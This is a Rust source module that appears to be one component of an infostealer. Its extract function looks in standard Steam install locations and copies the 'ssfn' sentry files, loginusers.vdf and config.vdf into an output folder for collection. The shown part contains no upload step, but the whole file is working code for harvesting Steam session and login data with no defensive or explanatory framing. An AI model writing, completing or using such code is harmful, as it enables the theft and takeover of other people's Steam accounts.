//! Steam session files.

use std::path::{Path, PathBuf};

use crate::paths;
use crate::util;

pub fn extract(out_dir: &Path) -> u64 {
    let candidates: [PathBuf; 3] = [
        PathBuf::from("C:\\Program Files (x86)\\Steam"),
        PathBuf::from("C:\\Program Files\\Steam"),
        paths::programdata().join("Steam"),
    ];
    for steam in candidates {
        if !steam.join("config").is_dir() {
            continue;
        }
        let dest = out_dir.join("Steam");
        let mut total = 0;
        if let Ok(entries) = std::fs::read_dir(&steam) {
            for entry in entries.flatten() {
                if entry.file_name().to_string_lossy().starts_with("ssfn") {
                    total += util::copy_file(&entry.path(), &dest.join(entry.file_name()), 4096).unwrap_or(0);
                }
            }
        }
        total += util::copy_tree(
            &steam.join("config"),
            &dest.join("config"),
            Some(&["loginusers.vdf", "config.vdf"]),
            &[],
            2 * 1024 * 1024,
            4 * 1024 * 1024,
        );
        return total;
    }
    0
}
